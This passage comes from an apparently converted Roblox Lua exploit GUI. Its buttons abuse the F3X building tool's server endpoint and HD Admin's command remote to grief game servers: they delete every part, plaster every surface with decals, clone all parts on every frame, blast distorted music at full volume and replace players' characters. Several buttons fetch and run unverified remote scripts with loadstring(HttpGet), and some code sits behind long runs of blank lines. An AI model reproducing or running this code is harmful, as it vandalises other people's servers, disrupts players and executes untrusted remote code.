							["TextureType"] = "Decal",
							["Texture"] = "rbxassetid://".. asset
						}
					}
				}
				_(args)
			end
	
			function spam(id)
				for i,v in game.workspace:GetDescendants() do
					if v:IsA("BasePart") then
						spawn(function()
							SetLocked(v,false)
							SpawnDecal(v,Enum.NormalId.Front)
							AddDecal(v,id,Enum.NormalId.Front)
	
							SpawnDecal(v,Enum.NormalId.Back)
							AddDecal(v,id,Enum.NormalId.Back)
	
							SpawnDecal(v,Enum.NormalId.Right)
							AddDecal(v,id,Enum.NormalId.Right)
	
							SpawnDecal(v,Enum.NormalId.Left)
							AddDecal(v,id,Enum.NormalId.Left)
	
							SpawnDecal(v,Enum.NormalId.Bottom)
							AddDecal(v,id,Enum.NormalId.Bottom)
	
							SpawnDecal(v,Enum.NormalId.Top)
							AddDecal(v,id,Enum.NormalId.Top)
						end)
					end
				end 
			end
			spam("15711167925")
		end)
	
		TextButton_3.Parent = Frame
		TextButton_3.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		TextButton_3.BackgroundTransparency = 0.500
		TextButton_3.BorderColor3 = Color3.fromRGB(0, 0, 0)
		TextButton_3.BorderSizePixel = 0
		TextButton_3.Position = UDim2.new(0.0645161271, 0, 0.376712322, 0)
		TextButton_3.Size = UDim2.new(0, 92, 0, 50)
		TextButton_3.Font = Enum.Font.SourceSans
		TextButton_3.Text = "Play Theme"
		TextButton_3.TextColor3 = Color3.fromRGB(255, 0, 0)
		TextButton_3.TextScaled = true
		TextButton_3.TextSize = 14.000
		TextButton_3.TextWrapped = true
		TextButton_3.MouseButton1Click:Connect(function()
	
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			local RequestCommand = ReplicatedStorage:WaitForChild("HDAdminHDClient").Signals.RequestCommandSilent
	
			RequestCommand:InvokeServer(";music 113271702672542")
			RequestCommand:InvokeServer(";pitch 0.2")
			RequestCommand:InvokeServer(";volume inf")
	
		end)
	
		TextButton_4.Parent = Frame
		TextButton_4.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		TextButton_4.BackgroundTransparency = 0.500
		TextButton_4.BorderColor3 = Color3.fromRGB(0, 0, 0)
		TextButton_4.BorderSizePixel = 0
		TextButton_4.Position = UDim2.new(0.602150559, 0, 0.376712322, 0)
		TextButton_4.Size = UDim2.new(0, 92, 0, 50)
		TextButton_4.Font = Enum.Font.SourceSans
		TextButton_4.Text = "Get Btools"
		TextButton_4.TextColor3 = Color3.fromRGB(255, 0, 0)
		TextButton_4.TextScaled = true
		TextButton_4.TextSize = 14.000
		TextButton_4.TextWrapped = true
		TextButton_4.MouseButton1Click:Connect(function()
	
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			local RequestCommand = ReplicatedStorage:WaitForChild("HDAdminHDClient").Signals.RequestCommandSilent
	
			RequestCommand:InvokeServer(";btools")
			RequestCommand:InvokeServer(";buildingtools")
	
		end)
	
		TextButton_5.Parent = Frame
		TextButton_5.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		TextButton_5.BackgroundTransparency = 0.500
		TextButton_5.BorderColor3 = Color3.fromRGB(0, 0, 0)
		TextButton_5.BorderSizePixel = 0
		TextButton_5.Position = UDim2.new(0.0645161271, 0, 0.623287678, 0)
		TextButton_5.Size = UDim2.new(0, 92, 0, 50)
		TextButton_5.Font = Enum.Font.SourceSans
		TextButton_5.Text = "Time Night"
		TextButton_5.TextColor3 = Color3.fromRGB(255, 0, 0)
		TextButton_5.TextScaled = true
		TextButton_5.TextSize = 14.000
		TextButton_5.TextWrapped = true
		TextButton_5.MouseButton1Click:Connect(function()
	
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			local RequestCommand = ReplicatedStorage:WaitForChild("HDAdminHDClient").Signals.RequestCommandSilent
	
			RequestCommand:InvokeServer(";time 0")
	
		end)
	
		TextButton_6.Parent = Frame
		TextButton_6.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		TextButton_6.BackgroundTransparency = 0.500
		TextButton_6.BorderColor3 = Color3.fromRGB(0, 0, 0)
		TextButton_6.BorderSizePixel = 0
		TextButton_6.Position = UDim2.new(0.602150559, 0, 0.623287678, 0)
		TextButton_6.Size = UDim2.new(0, 92, 0, 50)
		TextButton_6.Font = Enum.Font.SourceSans
		TextButton_6.Text = "Char all Java1x3x5x6"
		TextButton_6.TextColor3 = Color3.fromRGB(255, 0, 0)
		TextButton_6.TextScaled = true
		TextButton_6.TextSize = 14.000
		TextButton_6.TextWrapped = true
		TextButton_6.MouseButton1Click:Connect(function()
	
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			local RequestCommand = ReplicatedStorage:WaitForChild("HDAdminHDClient").Signals.RequestCommandSilent
	
			RequestCommand:InvokeServer(";char all Mropposition2")
	
		end)
	end)
end;
task.spawn(C_43);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_45()
local script = G2L["45"];
	script.Parent.MouseButton1Click:Connect(function()
		-- Loadstring generated for: https://raw.githubusercontent.com/voiderthedestroyerz/Scripts-archive/refs/heads/main/f3xguisbyme/simpleminigui.lua
		local url = "https://raw.githubusercontent.com/voiderthedestroyerz/Scripts-archive/refs/heads/main/f3xguisbyme/simpleminigui.lua"
		local success, result = pcall(function()
			return game:HttpGet(url)
		end)
		if not success then
			success, result = pcall(function()
				return HttpGet and HttpGet(url) or error("No HttpGet available")
			end)
		end
		if success and result then
			local func, err = loadstring(result)
			if func then
				func()
			else
				warn("Loadstring error: " .. tostring(err))
			end
		else
			warn("Failed to fetch script: " .. tostring(result))
		end
	end)
end;
task.spawn(C_45);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_47()
local script = G2L["47"];
	script.Parent.MouseButton1Click:Connect(function()
		loadstring(game:HttpGet("https://scriptblox.com/raw/Universal-Script-1sword1-f3x-gui-236762"))()
	end)
end;
task.spawn(C_47);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_49()
local script = G2L["49"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		local player = game.Players.LocalPlayer
		local char = player.Character
		local tool
		for i,v in player:GetDescendants() do
			if v.Name == "SyncAPI" then
				tool = v.Parent
			end
		end
		for i,v in game.ReplicatedStorage:GetDescendants() do
			if v.Name == "SyncAPI" then
				tool = v.Parent
			end
		end
		--craaa
		remote = tool.SyncAPI.ServerEndpoint
		function _(args)
			remote:InvokeServer(unpack(args))
		end
		function SetCollision(part,boolean)
			local args = {
				[1] = "SyncCollision",
				[2] = {
					[1] = {
						["Part"] = part,
						["CanCollide"] = boolean
					}
				}
			}
			_(args)
		end
		function SetAnchor(boolean,part)
			local args = {
				[1] = "SyncAnchor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Anchored"] = boolean
					}
				}
			}
			_(args)
		end
		function CreatePart(cf,parent)
			local args = {
				[1] = "CreatePart",
				[2] = "Normal",
				[3] = cf,
				[4] = parent
			}
			_(args)
		end
		function DestroyPart(part)
			local args = {
				[1] = "Remove",
				[2] = {
					[1] = part
				}
			}
			_(args)
		end
		function MovePart(part,cf)
			local args = {
				[1] = "SyncMove",
				[2] = {
					[1] = {
						["Part"] = part,
						["CFrame"] = cf
					}
				}
			}
			_(args)
		end
		function Resize(part,size,cf)
			local args = {
				[1] = "SyncResize",
				[2] = {
					[1] = {
						["Part"] = part,
						["CFrame"] = cf,
						["Size"] = size
					}
				}
			}
			_(args)
		end
		function AddMesh(part)
			local args = {
				[1] = "CreateMeshes",
				[2] = {
					[1] = {
						["Part"] = part
					}
				}
			}
			_(args)
		end
	
		function SetMesh(part,meshid)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["MeshId"] = "rbxassetid://"..meshid
					}
				}
			}
			_(args)
		end
		function SetTexture(part, texid)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["TextureId"] = "rbxassetid://"..texid
					}
				}
			}
			_(args)
		end
		function SetName(part, stringg)
			local args = {
				[1] = "SetName",
				[2] = {
					[1] = part
				},
				[3] = stringg
			}
	
			_(args)
		end
		function MeshResize(part,size)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["Scale"] = size
					}
				}
			}
			_(args)
		end
		function Weld(part1, part2,lead)
			local args = {
				[1] = "CreateWelds",
				[2] = {
					[1] = part1,
					[2] = part2
				},
				[3] = lead
			}
			_(args)
	
		end
		function SetLocked(part,boolean)
			local args = {
				[1] = "SetLocked",
				[2] = {
					[1] = part
				},
				[3] = boolean
			}
			_(args)
		end
		function SetTrans(part,int)
			local args = {
				[1] = "SyncMaterial",
				[2] = {
					[1] = {
						["Part"] = part,
						["Transparency"] = int
					}
				}
			}
			_(args)
		end
		function CreateSpotlight(part)
			local args = {
				[1] = "CreateLights",
				[2] = {
					[1] = {
						["Part"] = part,
						["LightType"] = "SpotLight"
					}
				}
			}
			_(args)
		end
		function SyncLighting(part,brightness)
			local args = {
				[1] = "SyncLighting",
				[2] = {
					[1] = {
						["Part"] = part,
						["LightType"] = "SpotLight",
						["Brightness"] = brightness
					}
				}
			}
			_(args)
		end
		function Color(part,color)
			local args = {
				[1] = "SyncColor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Color"] = color --[[Color3]],
						["UnionColoring"] = false
					}
				}
			}
			_(args)
		end
		function SpawnDecal(part,side)
			local args = {
				[1] = "CreateTextures",
				[2] = {
					[1] = {
						["Part"] = part,
						["Face"] = side,
						["TextureType"] = "Decal"
					}
				}
			}
	
			_(args)
		end
		function AddDecal(part,asset,side)
			local args = {
				[1] = "SyncTexture",
				[2] = {
					[1] = {
						["Part"] = part,
						["Face"] = side,
						["TextureType"] = "Decal",
						["Texture"] = "rbxassetid://".. asset
					}
				}
			}
			_(args)
		end
	
		function spam(id)
			for i,v in game.workspace:GetDescendants() do
				if v:IsA("BasePart") then
					spawn(function()
						SetLocked(v,false)
						SpawnDecal(v,Enum.NormalId.Front)
						AddDecal(v,id,Enum.NormalId.Front)
	
						SpawnDecal(v,Enum.NormalId.Back)
						AddDecal(v,id,Enum.NormalId.Back)
	
						SpawnDecal(v,Enum.NormalId.Right)
						AddDecal(v,id,Enum.NormalId.Right)
	
						SpawnDecal(v,Enum.NormalId.Left)
						AddDecal(v,id,Enum.NormalId.Left)
	
						SpawnDecal(v,Enum.NormalId.Bottom)
						AddDecal(v,id,Enum.NormalId.Bottom)
	
						SpawnDecal(v,Enum.NormalId.Top)
						AddDecal(v,id,Enum.NormalId.Top)
					end)
				end
			end 
		end
		spam("8979672")
	
	end)
end;
task.spawn(C_49);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_4b()
local script = G2L["4b"];
	script.Parent.MouseButton1Click:Connect(function()
	    --[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		loadstring(game:HttpGet("https://scriptblox.com/raw/Universal-Script-C00lgui-f3x-9682"))()	
	end)
	
end;
task.spawn(C_4b);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_4d()
local script = G2L["4d"];
	script.Parent.MouseButton1Click:Connect(function()
	   --[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		loadstring(game:HttpGet("https://scriptblox.com/raw/Universal-Script-k00pgui-v8-F3X-EDITON-52670"))()
	end)
	
end;
task.spawn(C_4d);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_4f()
local script = G2L["4f"];
	script.Parent.MouseButton1Click:Connect(function()
	   --[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		local Players = game:GetService("Players")
		local player = Players.LocalPlayer
		local playerGui = player:WaitForChild("PlayerGui")
	
		local timeout = 60 
		local interval = 0.5 
		local elapsed = 0
		local found = false
	
		while elapsed < timeout do
			if playerGui:FindFirstChild("HDAdminInterface") then
				found = true
				break
			end
			task.wait(interval)
			elapsed = elapsed + interval
		end
	
		if found then
			loadstring(game:HttpGet("https://raw.githubusercontent.com/esivydkin-eng/nyxes-F3X-gui-original-source/refs/heads/main/NYXES%20F3X%20GUI%20V2"))(true)
		else
			warn("[NYX BOOT]: Timeout exceeded. Please try again later or make sure that HDAdmin is actually present in this place.")
	
			pcall(function()
				game:GetService("StarterGui"):SetCore("SendNotification", {
					Title = "NYX Boot Error",
					Text = "Timeout exceeded. Please try again later or make sure HDAdmin is in this place.",
					Duration = 7
				})
			end)
		end
	end)
	
end;
task.spawn(C_4f);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_52()
local script = G2L["52"];
	script.Parent.MouseButton1Click:Connect(function()
		--NOT BY ME
		--copy n pasted from 1sw0rd1's model to f3x, credits to him!
		local Players = game:GetService("Players")
		local player = Players.LocalPlayer
	
		local character = player.Character 
	
		local player = game.Players.LocalPlayer
		local char = player.Character
	
		local backpack = player.Backpack
	
		local function getf3x()
			for _, v in ipairs(backpack:GetChildren()) do
				if v:FindFirstChild("SyncAPI") then
					return v
				end
			end
			for _, v in ipairs(char:GetChildren()) do
				if v:FindFirstChild("SyncAPI") then
					return v
				end
			end
	
			return nil
		end
	
		-- get all info
	
		local f3x = getf3x()
		if not f3x then
			warn("you dont have f3x skid")
		end
		local syncapi = f3x.SyncAPI
		local serverendpoint = syncapi.ServerEndpoint
	
		local function delete(part)
			local args = {
				[1] = "Remove",
				[2] = {
					[1] = part
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		local function deleteall()
			for _, v in ipairs(workspace:GetDescendants()) do
				if (v:IsA("BasePart") or v:IsA("UnionOperation")) and v.Name ~= "Sky" then
					spawn(function()
						delete(v)
					end)
				end
			end
		end
	
		deleteall()
	
	end)
end;
task.spawn(C_52);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_55()
local script = G2L["55"];
	script.Parent.MouseButton1Click:Connect(function()
		--NOT BY ME
	
		local player = game.Players.LocalPlayer
		local char = player.Character
		local tool
	
		for _,v in ipairs(player:GetDescendants()) do
			if v.Name == "SyncAPI" then
				tool = v.Parent
			end
		end
		for _,v in ipairs(game.ReplicatedStorage:GetDescendants()) do
			if v.Name == "SyncAPI" then
				tool = v.Parent
			end
		end
	
		if not tool then return end
	
		local remote = tool.SyncAPI.ServerEndpoint
		local function _(args)
			remote:InvokeServer(unpack(args))
		end
	
		function SetAnchor(boolean,part)
			local args = {
				[1] = "SyncAnchor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Anchored"] = boolean
					}
				}
			}
			_(args)
		end
	
		function SetLocked(part,boolean)
			local args = {
				[1] = "SetLocked",
				[2] = {
					[1] = part
				},
				[3] = boolean
			}
			_(args)
		end
	
		function Unanchor()
			for _,v in ipairs(workspace:GetDescendants()) do
				if v:IsA("BasePart") then
					local skip = false
	
					if v.Name == "Sky" then
						skip = true
					end
	
					local mesh = v:FindFirstChildOfClass("SpecialMesh")
					if mesh and tostring(mesh.MeshId):find("111891702759441") then
						skip = true
					end
	
					if v:IsA("MeshPart") and tostring(v.MeshId):find("111891702759441") then
						skip = true
					end
	
					if not skip then
						task.spawn(function()
							SetLocked(v,true)
							SetAnchor(true,v)
						end)
					end
				end
			end
		end
	
		Unanchor()
	
	end)
end;
task.spawn(C_55);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_58()
local script = G2L["58"];
	script.Parent.MouseButton1Click:Connect(function()
		--█   █  ███  ████  █   █ ███ █   █  ███       ████  ████  ███ █   █  ███  █████ █████     ████  ███  ████  ███ ████  █████     ███  █   █ █████  ███  ████  █   
		--█░  █░█ ░░█ █░░░█ ██  █░ █░░██  █░█ ░░░ █    █░░░█ █░░░█  █░░█░  █░█ ░░█  ░█░░░█░░░░░   █ ░░░░█ ░░░ █░░░█  █░░█░░░█  ░█░░░   █ ░░█ █░  █░█░░░░░█ ░░█ █░░░█ █░  
		--█░█ █░█████░████░░█░█ █░░█░░█░█ █░█░ ██░ ░   ████░░████░░ █░░█░░ █░█████░  █░░░████░░░   ███░░█░ ░░░████░░ █░░████░░  █░░░░  █████░█████░████░░█████░█░░░█░█░░ 
		--██░██░█░░░█░█░░█░ █░░██░░█░░█░░██░█░░ █░█ ░  █░░░░ █░░█░ ░█░░ █░█ ░█░░░█░░ █░░ █░░░░      ░░█ █░░   █░░█░ ░█░░█░░░░ ░ █░░    █░░░█░█░░░█░█░░░░ █░░░█░█░░ █░░░░ 
		--█░░ █░█░░░█░█░░░█░█░░ █░███░█░░ █░░███ ░░░   █░░░░░█░░░█░███░  █ ░ █░░░█░░ █░░ █████░   ████░░ ███  █░░░█░███░█░░░░░  █░░    █░░░█░█░░░█░█████░█░░░█░████ ░█ ░ 
		--░░░ ░░░░  ░░░░  ░ ░░  ░░░░░ ░░  ░░ ░░░ ░ ░   ░░    ░░  ░ ░░░   ░ ░ ░░  ░░  ░░  ░░░░░    ░░░░ ░ ░░░  ░░  ░ ░░░ ░░      ░░     ░░  ░░░░  ░░░░░░░ ░░  ░░░░░░ ░░  
		--░   ░ ░   ░ ░   ░ ░   ░ ░░░ ░   ░  ░░░       ░     ░   ░ ░░░   ░   ░   ░   ░   ░░░░░    ░░░░   ░░░  ░   ░ ░░░ ░       ░      ░   ░ ░   ░ ░░░░░ ░   ░ ░░░░  ░ 
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	 --NOT BY ME BTW
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
		--i putted alldis just for you dont show this for accident <3
		--made by pickelover, credits to him!!
		local ReplicatedStorage = game:GetService("ReplicatedStorage")
	
		local Players = game:GetService("Players")
		local workspace = game:GetService("Workspace")
		local player = Players.LocalPlayer
	
		local function findTool()
			local char = player.Character or player.CharacterAdded:Wait()
	
			for _, v in ipairs(char:GetChildren()) do
				if v:IsA("Tool") and v:FindFirstChild("SyncAPI") then
					return v
				end
			end
	
			for _, v in ipairs(player.Backpack:GetChildren()) do
				if v:IsA("Tool") and v:FindFirstChild("SyncAPI") then
					return v
				end
			end
		end
	
		local tool = findTool()
		if not tool then return end
	
		local remote = tool.SyncAPI.ServerEndpoint
		local function call(a)
			return remote:InvokeServer(unpack(a))
		end
	
		for _, stupidguy in ipairs(workspace:GetDescendants()) do
	
	
			task.spawn(function()
				call({ "CreateMeshes", { { Part = stupidguy } } })
			end)
	
			task.spawn(function()
				call({
					"SyncMesh",
					{{
						Part = stupidguy,
						MeshId = "rbxassetid://12902786354",
					}}
				})
			end)
			game:GetService("RunService").Heartbeat:Connect(function()
				local clonething = {
					[1] = "Clone",
					[2] = {
						[1] = stupidguy
					},
					[3] = game.Workspace
				}
	
				remote:InvokeServer(unpack(clonething))
	
			end)
		end
	end)
end;
task.spawn(C_58);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_5b()
local script = G2L["5b"];
	local button = script.Parent
	
	button.Activated:Connect(function()
		--not by me
		local player = game.Players.LocalPlayer
		local char = player.Character
		local backpack = player.Backpack
	
		local function getf3x()
			for _, v in ipairs(backpack:GetChildren()) do
				if v:FindFirstChild("SyncAPI") then
					return v
				end
			end
			for _, v in ipairs(char:GetChildren()) do
				if v:FindFirstChild("SyncAPI") then
					return v
				end
			end
			return nil
		end
	
		local f3x = getf3x()
		if not f3x then
			warn("you dont have f3x skid")
			return
		end
	
		local syncapi = f3x.SyncAPI
		local serverendpoint = syncapi.ServerEndpoint
	
		-- create a mesh instance on a part
		local function makemesh(part)
			local args = {
				[1] = "CreateMeshes",
				[2] = {
					[1] = {
						["Part"] = part
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		-- mesh every part in the workspace
		local function meshall()
			for _, v in ipairs(workspace:GetDescendants()) do
				if v:IsA("BasePart") or v:IsA("UnionOperation") then
					spawn(function()
						makemesh(v)
					end)
				end
			end
		end
	
		meshall()
	end)
end;
task.spawn(C_5b);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_5e()
local script = G2L["5e"];
	script.Parent.MouseButton1Click:Connect(function()
		local Players = game:GetService("Players")
		local ReplicatedStorage = game:GetService("ReplicatedStorage")
		local player = Players.LocalPlayer
		if not player then return end
	
		local tool
	
		local function findSyncAPITool()
			for _, v in pairs(player:GetDescendants()) do
				if v.Name == "SyncAPI" then
					return v.Parent
				end
			end
			for _, v in pairs(ReplicatedStorage:GetDescendants()) do
				if v.Name == "SyncAPI" then
					return v.Parent
				end
			end
		end
	
		tool = findSyncAPITool()
		if not tool or not tool:FindFirstChild("SyncAPI") then return end
	
		local remote = tool.SyncAPI:FindFirstChild("ServerEndpoint")
		if not remote then return end
	
		local function invoke(args)
			remote:InvokeServer(unpack(args))
		end
	
		local function SetLocked(part, boolean)
			invoke({ "SetLocked", { part }, boolean })
		end
	
		local function hasBlockedMesh(part)
			for _, child in ipairs(part:GetChildren()) do
				if child:IsA("SpecialMesh") or child:IsA("Mesh") then
					if child.MeshId and tostring(child.MeshId):find("111891702759441") then
						return true
					end
				end
			end
			return false
		end
	
		local function MakeNeon()
			for _, v in pairs(workspace:GetDescendants()) do
				if v:IsA("BasePart") and not hasBlockedMesh(v) then
					task.spawn(function()
						SetLocked(v, false)
						invoke({ "SyncMaterial", { { Part = v, Material = Enum.Material.Neon } } })
					end)
				end
			end
		end
	
		MakeNeon()
	
	   --NOT BY ME
	end)
end;
task.spawn(C_5e);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_62()
local script = G2L["62"];
	script.Parent.MouseButton1Click:Connect(function()
		local ReplicatedStorage = game:GetService("ReplicatedStorage")
		local RequestCommand = ReplicatedStorage:WaitForChild("HDAdminHDClient").Signals.RequestCommandSilent
		
		RequestCommand:InvokeServer(";disco")
	end)
end;
task.spawn(C_62);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_65()
local script = G2L["65"];
	script.Parent.MouseButton1Click:Connect(function()
		--█   █  ███  ████  █   █ ███ █   █  ███       ████  ████  ███ █   █  ███  █████ █████     ████  ███  ████  ███ ████  █████     ███  █   █ █████  ███  ████  █   
		--█░  █░█ ░░█ █░░░█ ██  █░ █░░██  █░█ ░░░ █    █░░░█ █░░░█  █░░█░  █░█ ░░█  ░█░░░█░░░░░   █ ░░░░█ ░░░ █░░░█  █░░█░░░█  ░█░░░   █ ░░█ █░  █░█░░░░░█ ░░█ █░░░█ █░  
		--█░█ █░█████░████░░█░█ █░░█░░█░█ █░█░ ██░ ░   ████░░████░░ █░░█░░ █░█████░  █░░░████░░░   ███░░█░ ░░░████░░ █░░████░░  █░░░░  █████░█████░████░░█████░█░░░█░█░░ 
		--██░██░█░░░█░█░░█░ █░░██░░█░░█░░██░█░░ █░█ ░  █░░░░ █░░█░ ░█░░ █░█ ░█░░░█░░ █░░ █░░░░      ░░█ █░░   █░░█░ ░█░░█░░░░ ░ █░░    █░░░█░█░░░█░█░░░░ █░░░█░█░░ █░░░░ 
		--█░░ █░█░░░█░█░░░█░█░░ █░███░█░░ █░░███ ░░░   █░░░░░█░░░█░███░  █ ░ █░░░█░░ █░░ █████░   ████░░ ███  █░░░█░███░█░░░░░  █░░    █░░░█░█░░░█░█████░█░░░█░████ ░█ ░ 
		--░░░ ░░░░  ░░░░  ░ ░░  ░░░░░ ░░  ░░ ░░░ ░ ░   ░░    ░░  ░ ░░░   ░ ░ ░░  ░░  ░░  ░░░░░    ░░░░ ░ ░░░  ░░  ░ ░░░ ░░      ░░     ░░  ░░░░  ░░░░░░░ ░░  ░░░░░░ ░░  
		--░   ░ ░   ░ ░   ░ ░   ░ ░░░ ░   ░  ░░░       ░     ░   ░ ░░░   ░   ░   ░   ░   ░░░░░    ░░░░   ░░░  ░   ░ ░░░ ░       ░      ░   ░ ░   ░ ░░░░░ ░   ░ ░░░░  ░ 
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
	
		--i putted alldis just for you dont show this for accident <3
		--credits to elv4r0x for doing the original script, i just copied the formula!!
		local player = game.Players.LocalPlayer
		local char = player.Character
		local tool
	
		for i, v in player:GetDescendants() do
			if v.Name == "SyncAPI" and v.Parent:FindFirstChild("Tools") and not v.Parent:FindFirstChild("Tools"):FindFirstChild("Marketplace") then
				tool = v.Parent
			end
		end
	
		if tool == nil then
			for i, v in player:GetDescendants() do
				if v.Name == "SyncAPI" then
					tool = v.Parent
				end
			end
		end
	
		remote = tool.SyncAPI.ServerEndpoint
	
		function _(args)
			return remote:InvokeServer(unpack(args))
		end
	
		local function CreatePart(cf, parent, pt)
			local args = {
				[1] = "CreatePart",
				[2] = pt,
				[3] = cf,
				[4] = parent
			}
			return _(args)
		end
	
		function Resize(part, size, cf)
			local args = {
				[1] = "SyncResize",
				[2] = {
					[1] = {
						["Part"] = part,
						["CFrame"] = cf,
						["Size"] = size
					}
				}
			}
			_(args)
		end
	
		function Color(part, color)
			local args = {
				[1] = "SyncColor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Color"] = color,
						["UnionColoring"] = false
					}
				}
			}
			_(args)
		end
	
		function SetLocked(part, boolean)
			local args = {
				[1] = "SetLocked",
				[2] = { [1] = part },
				[3] = boolean
			}
			_(args)
		end
	
		hrpx = math.floor(char.HumanoidRootPart.CFrame.x)
		hrpz = math.floor(char.HumanoidRootPart.CFrame.z)
		hrpy = math.floor(char.HumanoidRootPart.CFrame.y)
	
		local colors = {
			Color3.new(255/255,0/255,0/255),
			Color3.new(255/255,85/255,0/255),
			Color3.new(218/255,218/255,0/255),
			Color3.new(0/255,190/255,0/255),
			Color3.new(0/255,85/255,255/255),
			Color3.new(0/255,0/255,127/255),
			Color3.new(170/255,0/255,255/255),
			Color3.new(0/255,204/255,204/255),
			Color3.new(255/255,85/255,127/255),
			Color3.new(0/255,0/255,0/255),
			Color3.new(255/255,255/255,255/255)
		}
	
		function SpawnBasePlate()
			task.defer(function()
				local base = CreatePart(CFrame.new(hrpx, hrpy - 1, hrpz), workspace, "Normal")
	
				Resize(base, Vector3.new(2048, 0.5, 2048), CFrame.new(hrpx, hrpy - 1, hrpz))
	
				local matArgs = {
					[1] = "SyncMaterial",
					[2] = {
						[1] = {
							["Part"] = base,
							["Material"] = Enum.Material.ForceField
						}
					}
				}
				_(matArgs)
	
				local colArgs = {
					[1] = "SyncCollision",
					[2] = {
						[1] = {
							["Part"] = base,
							["CanCollide"] = false
						}
					}
				}
				_(colArgs)
	
				Color(base, colors[1])
				SetLocked(base, true)
	
				local index = 1
				while base and base.Parent do
					index = (index % #colors) + 1
					Color(base, colors[index])
					task.wait(0.5)
				end
			end)
		end
	
		SpawnBasePlate()
		
		--NOT BY NE
	end)
end;
task.spawn(C_65);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_68()
local script = G2L["68"];
	script.Parent.MouseButton1Click:Connect(function()
		local Players = game:GetService("Players")
		local LocalPlayer = Players.LocalPlayer
	
		-- ik ur reading this,ts locates for ur f3x in case ur stupid and dont have it
		local function getF3X()
			local char = LocalPlayer.Character
			local backpack = LocalPlayer:FindFirstChild("Backpack")
	
			if char then
				for _, item in ipairs(char:GetChildren()) do
					if item:FindFirstChild("SyncAPI") then
						return item
					end
				end
			end
	
			if backpack then
				for _, item in ipairs(backpack:GetChildren()) do
					if item:FindFirstChild("SyncAPI") then
						return item
					end
				end
			end
	
			return nil
		end
	
		local f3xTool = getF3X()
	
		if f3xTool then
			local syncAPI = f3xTool:WaitForChild("SyncAPI")
			local serverEndpoint = syncAPI:WaitForChild("ServerEndpoint")
	
			-- creates the initial part
			local baseplate = serverEndpoint:InvokeServer("CreatePart", "Normal", CFrame.new(0, -10, 0), workspace)
	
			if baseplate then
				-- resizes to the standard baseplate
				serverEndpoint:InvokeServer("SyncResize", {
					{
						Part = baseplate,
						CFrame = CFrame.new(0, -10, 0),
						Size = Vector3.new(2048, 20, 2048)
					}
				})
	
				-- sets color ot gray so its more realistic to the one from the studio
				serverEndpoint:InvokeServer("SyncColor", {
					{
						Part = baseplate,
						Color = Color3.fromRGB(163, 162, 165),
						UnionColoring = true
					}
				})
	
				serverEndpoint:InvokeServer("SyncMaterial", {
					{
						Part = baseplate,
						Material = Enum.Material.Plastic,
						Transparency = 0,
						Reflectance = 0
					}
				})
	
				-- anchors and locks it
				serverEndpoint:InvokeServer("SyncAnchor", {
					{
						Part = baseplate,
						Anchored = true
					}
				})
	
				serverEndpoint:InvokeServer("SetLocked", { baseplate }, true)
				serverEndpoint:InvokeServer("SetName", { baseplate }, "Baseplate")
			end
		else
			warn("u dont fucking have f3x")
		end
	
	end)
end;
task.spawn(C_68);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_6b()
local script = G2L["6b"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
	--[[
	Made By | @Teambald
	Note | Please leave this credit if you will use in your guis this script!!
	Warning | Btw this is a remake from a script made by itsKittyyyGD :}
	Credits | credits to itsKittyyyGD him created the original script!
	]]
		local Players = game:GetService("Players")
		local RunService = game:GetService("RunService")
	
		local player = Players.LocalPlayer
		local char = player.Character or player.CharacterAdded:Wait()
		local tool
	
		for _,v in player:GetDescendants() do
